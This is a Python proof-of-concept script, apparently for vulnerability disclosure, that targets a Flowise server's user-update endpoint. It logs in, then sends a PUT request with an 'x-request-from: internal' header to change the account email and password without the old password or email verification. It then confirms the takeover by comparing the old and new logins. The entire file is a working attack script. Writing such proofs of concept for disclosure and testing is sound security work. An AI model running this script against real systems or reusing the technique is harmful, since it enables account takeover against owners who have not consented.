import os
import sys
import uuid

import requests

BASE = os.environ.get("FLOWISE_BASE", "http://127.0.0.1:3000").rstrip("/")
EMAIL = os.environ.get("FLOWISE_EMAIL", "poc@example.com")
PASSWORD = os.environ.get("FLOWISE_PASSWORD", "Passw0rd!")


def main() -> None:
    s = requests.Session()
    r = s.post(f"{BASE}/api/v1/auth/login",
               json={"email": EMAIL, "password": PASSWORD}, timeout=15)
    if r.status_code != 200:
        print("login failed:", r.status_code, r.text[:200])
        sys.exit(2)
    user = r.json()

    new_email = f"attacker-{uuid.uuid4().hex[:6]}@example.com"
    new_password = "NewPassw0rd!" + uuid.uuid4().hex[:4]

    # No old password, no email verification: the endpoint trusts the body.
    r = s.put(
        f"{BASE}/api/v1/user",
        json={"id": user["id"], "email": new_email, "password": new_password},
        headers={"x-request-from": "internal"},
        timeout=15,
    )
    if r.status_code != 200:
        print("update failed:", r.status_code, r.text[:300])
        sys.exit(2)

    new_login = requests.post(f"{BASE}/api/v1/auth/login",
                              json={"email": new_email, "password": new_password},
                              timeout=15)
    old_login = requests.post(f"{BASE}/api/v1/auth/login",
                              json={"email": EMAIL, "password": PASSWORD}, timeout=15)

    if new_login.status_code == 200 and old_login.status_code != 200:
        print("VULNERABLE: email and password changed without old-password check")
        print("  new email:", new_email)
        print("  new login:", new_login.status_code, "old login:", old_login.status_code)
    else:
        print("NOT VULNERABLE:", new_login.status_code, old_login.status_code)


if __name__ == "__main__":
    main()
